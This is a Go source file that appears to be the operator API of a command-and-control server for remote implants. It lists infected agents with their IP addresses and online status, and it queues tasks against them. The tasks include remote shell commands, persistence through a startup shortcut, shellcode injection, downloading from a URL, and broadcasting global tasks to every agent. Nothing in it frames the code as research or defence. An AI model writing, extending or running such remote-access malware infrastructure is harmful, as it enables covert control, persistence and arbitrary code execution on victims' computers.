package api

import (
	"encoding/json"
	"net/http"
	"strings"
	"time"

	"server/db"
	"server/persist"
	"server/tasks"
)

type agentDTO struct {
	ID       string            `json:"id"`
	Info     map[string]string `json:"info"`
	Created  int64             `json:"created"`
	LastSeen int64             `json:"last_seen"`
	IP       string            `json:"ip"`
	AgeSec   int64             `json:"age_sec"`
	Online   bool              `json:"online"`
	ShortID  string            `json:"short_id"`
}

func parseInfo(raw string) map[string]string {
	out := map[string]string{}
	if raw == "" {
		return out
	}
	var m map[string]any
	if err := json.Unmarshal([]byte(raw), &m); err != nil {
		return out
	}
	for k, v := range m {
		out[k] = toString(v)
	}
	return out
}

func toString(v any) string {
	switch t := v.(type) {
	case string:
		return t
	case bool:
		if t {
			return "true"
		}
		return "false"
	case float64:
		return strings.TrimRight(strings.TrimRight(jsonNumber(t), "0"), ".")
	default:
		b, _ := json.Marshal(v)
		return string(b)
	}
}

func jsonNumber(f float64) string {
	b, _ := json.Marshal(f)
	return string(b)
}

func toAgentDTO(a db.Agent) agentDTO {
	age := time.Now().Unix() - a.LastSeen
	if age < 0 {
		age = 0
	}
	short := a.ID
	if len(short) > 8 {
		short = short[:8]
	}
	return agentDTO{
		ID:       a.ID,
		Info:     parseInfo(a.Info),
		Created:  a.Created,
		LastSeen: a.LastSeen,
		IP:       a.IP,
		AgeSec:   age,
		Online:   age < 90,
		ShortID:  short,
	}
}

func (s *Server) agents(w http.ResponseWriter, r *http.Request) {
	if !method(w, r, http.MethodGet) {
		return
	}
	list, err := db.AgentList()
	if err != nil {
		fail(w, http.StatusInternalServerError, err.Error())
		return
	}
	out := make([]agentDTO, 0, len(list))
	for _, a := range list {
		out = append(out, toAgentDTO(a))
	}
	writeJSON(w, http.StatusOK, map[string]any{"agents": out})
}

func (s *Server) agent(w http.ResponseWriter, r *http.Request) {
	rest := strings.TrimPrefix(r.URL.Path, "/api/agents/")
	if rest == "" {
		s.agents(w, r)
		return
	}

	agentID := rest
	action := ""
	if i := strings.Index(rest, "/"); i >= 0 {
		agentID = rest[:i]
		action = strings.Trim(rest[i+1:], "/")
	}

	switch action {
	case "":
		s.agentInfo(w, r, agentID)
	case "results":
		s.agentResults(w, r, agentID)
	case "task":
		s.agentTask(w, r, agentID)
	default:
		fail(w, http.StatusNotFound, "unknown agent action")
	}
}

func (s *Server) agentInfo(w http.ResponseWriter, r *http.Request, id string) {
	if !method(w, r, http.MethodGet) {
		return
	}
	list, err := db.AgentList()
	if err != nil {
		fail(w, http.StatusInternalServerError, err.Error())
		return
	}
	for _, a := range list {
		if a.ID == id {
			writeJSON(w, http.StatusOK, map[string]any{"agent": toAgentDTO(a)})
			return
		}
	}
	fail(w, http.StatusNotFound, "agent not found")
}

func (s *Server) agentResults(w http.ResponseWriter, r *http.Request, id string) {
	if !method(w, r, http.MethodGet) {
		return
	}
	if !db.AgentExists(id) {
		fail(w, http.StatusNotFound, "agent not found")
		return
	}
	list, err := db.ResultList(id)
	if err != nil {
		fail(w, http.StatusInternalServerError, err.Error())
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"results": list})
}

func (s *Server) results(w http.ResponseWriter, r *http.Request) {
	if !method(w, r, http.MethodGet) {
		return
	}
	agentID := r.URL.Query().Get("agent_id")
	if agentID == "" {
		fail(w, http.StatusBadRequest, "agent_id is required")
		return
	}
	s.agentResults(w, r, agentID)
}

type taskRequest struct {
	Type    string `json:"type"`
	Command string `json:"command"`
	Path    string `json:"path"`
	File    string `json:"file"`
	URL     string `json:"url"`
}

func (s *Server) agentTask(w http.ResponseWriter, r *http.Request, id string) {
	if !method(w, r, http.MethodPost) {
		return
	}
	if !db.AgentExists(id) {
		fail(w, http.StatusNotFound, "agent not found")
		return
	}

	var req taskRequest
	if !decodeJSON(w, r, &req) {
		return
	}

	var task map[string]any
	var extra map[string]any
	switch req.Type {
	case "shell_start", "shell_read", "shell_stop", "shell_exec":
		action := strings.TrimPrefix(req.Type, "shell_")
		data := map[string]any{"action": action}
		if action == "exec" {
			if strings.TrimSpace(req.Command) == "" {
				fail(w, http.StatusBadRequest, "command is required")
				return
			}
			data["data"] = req.Command
		}
		task = map[string]any{"shell": data}
	case "persist":
		if strings.TrimSpace(req.Path) == "" {
			fail(w, http.StatusBadRequest, "path is required")
			return
		}
		name, command := persist.StartupShortcut(req.Path)
		task = map[string]any{"shell": map[string]any{"action": "exec", "data": command}}
		extra = map[string]any{"name": name}
	case "shellcode":
		if err := tasks.QueueShellcodeFile(id, req.File, 32); err != nil {
			fail(w, http.StatusBadRequest, err.Error())
			return
		}
		writeJSON(w, http.StatusOK, map[string]any{"ok": true})
		return
	case "url":
		if err := tasks.ImageDownloadWithUrl(id, req.URL); err != nil {
			fail(w, http.StatusBadRequest, err.Error())
			return
		}
		writeJSON(w, http.StatusOK, map[string]any{"ok": true})
		return
	case "exit":
		task = map[string]any{"exit": true}
	default:
		fail(w, http.StatusBadRequest, "unknown task type")
		return
	}

	if err := tasks.TaskAdd(id, task); err != nil {
		fail(w, http.StatusInternalServerError, err.Error())
		return
	}
	resp := map[string]any{"ok": true}
	for k, v := range extra {
		resp[k] = v
	}
	writeJSON(w, http.StatusOK, resp)
}

func (s *Server) tasks(w http.ResponseWriter, r *http.Request) {
	// Placeholder for a per-agent task queue view. The current schema deletes
	// tasks as soon as they are delivered, so there is nothing durable to list.
	if !method(w, r, http.MethodGet) {
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"tasks": []any{}})
}

func (s *Server) global(w http.ResponseWriter, r *http.Request) {
	switch r.Method {
	case http.MethodGet:
		list, err := db.GlobalTaskList()
		if err != nil {
			fail(w, http.StatusInternalServerError, err.Error())
			return
		}
		writeJSON(w, http.StatusOK, map[string]any{"tasks": list})
	case http.MethodPost:
		var req struct {
			Payload any    `json:"payload"`
			Raw     string `json:"raw"`
		}
		if !decodeJSON(w, r, &req) {
			return
		}
		var raw []byte
		var err error
		if req.Raw != "" {
			raw = []byte(req.Raw)
			var obj map[string]any
			if err := json.Unmarshal(raw, &obj); err != nil {
				fail(w, http.StatusBadRequest, "invalid JSON")
				return
			}
		} else {
			raw, err = json.Marshal(req.Payload)
			if err != nil {
				fail(w, http.StatusBadRequest, err.Error())
				return
			}
		}
		hash := dedupeHash(string(raw))
		id, isNew, err := db.GlobalTaskAdd(string(raw), hash)
		if err != nil {
			fail(w, http.StatusInternalServerError, err.Error())
			return
		}
		writeJSON(w, http.StatusOK, map[string]any{"ok": true, "id": id, "created": isNew})
	case http.MethodDelete:
		if err := db.GlobalTaskClear(); err != nil {
			fail(w, http.StatusInternalServerError, err.Error())
			return
		}
		writeJSON(w, http.StatusOK, map[string]any{"ok": true})
	default:
		fail(w, http.StatusMethodNotAllowed, "method not allowed")
	}
}

func dedupeHash(s string) string {
	h := uint32(5381)
	for i := 0; i < len(s); i++ {
		h = (h<<5 + h) + uint32(s[i])
	}
	const hexDigits = "0123456789abcdef"
	out := make([]byte, 8)
	for i := 7; i >= 0; i-- {
		out[i] = hexDigits[h&0xF]
		h >>= 4
	}
	return string(out)
}
